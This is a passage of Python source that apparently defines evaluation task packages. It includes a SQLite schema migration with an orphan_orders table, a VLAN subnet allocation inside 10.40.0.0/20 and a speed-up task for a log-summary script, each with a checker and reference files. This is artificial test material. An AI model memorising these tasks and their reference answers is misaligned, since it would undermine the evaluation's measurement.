          "- orders(id, user_id, amount_cents, created): user_id NOT NULL, a foreign key to users(id), with an index; it replaces user_email, matched the same way.\n"
          "- Orders whose email matches no user, or is empty, move unchanged to a new table orphan_orders(id, user_email, amount_cents, created).\n"
          "- Ids, amounts and dates stay the same. Set user_version to 2. Running it on a version 2 database must change nothing.\n"
          "It will be run on a fresh copy of the version 1 database, so test on copies of app.db."),
 "subnet-plan": dict(kind="network", check=check_plan, files={"vlans.csv": "vlan,name,hosts\n" + "".join(f"{v},{n},{h}\n" for v, n, h in VLANS)}, ref={"plan.json": json.dumps(plan())},
   prompt="Give every VLAN in vlans.csv a subnet inside 10.40.0.0/20. 10.40.4.0/24 is reserved and must not be used. Each VLAN gets the smallest subnet with room "
          "for its hosts plus a gateway (network and broadcast addresses are not usable). Allocate the VLANs by host count, largest first (ties: lower VLAN id first), "
          "each at the lowest free address where its subnet fits, aligned to its size. Write plan.json mapping each VLAN id (as a string) to "
          "{\"subnet\": \"a.b.c.d/n\", \"gateway\": first usable address, \"broadcast\": ...}, and \"unallocated\" to a list of the VLAN ids that do not fit."),
 "speed-up": dict(kind="coding", check=check_logstats, files={"logstats.py": LOGSTATS}, ref={"logstats.py": LOGSTATS_REF},
   prompt="logstats.py prints the right summary of a request log, but it takes far too long on real logs. Make it fast: under 5 seconds for a 300,000-line log, "
          "with exactly the same output as now on every input, including odd lines. Python standard library only."),
}
